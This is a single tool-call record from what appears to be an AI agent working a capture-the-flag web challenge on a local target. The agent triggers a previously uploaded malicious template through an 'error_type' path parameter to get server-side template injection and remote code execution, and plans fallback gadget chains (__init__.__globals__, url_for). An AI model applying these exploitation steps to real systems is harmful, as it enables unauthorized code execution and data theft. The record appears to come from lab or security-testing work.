# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 触发刚上传的request链RCE模板读取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含flag则完成；若500则改用self.__init__.__globals__或url_for链","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"headers\": \"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4\", \"https\": \"auto\", \"keyword\": \"flag\", \"method\": \"GET\", \"query-params\": \"error_type=images/rce_req.html\u0026error_message=test\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32788/error\"}","human_readable_thought":"触发刚上传的request链RCE模板读取flag","identifier":"trigger_rce_req_include","next_movements":[{"id":"upload_malicious_template","op":"doing"}]}
```

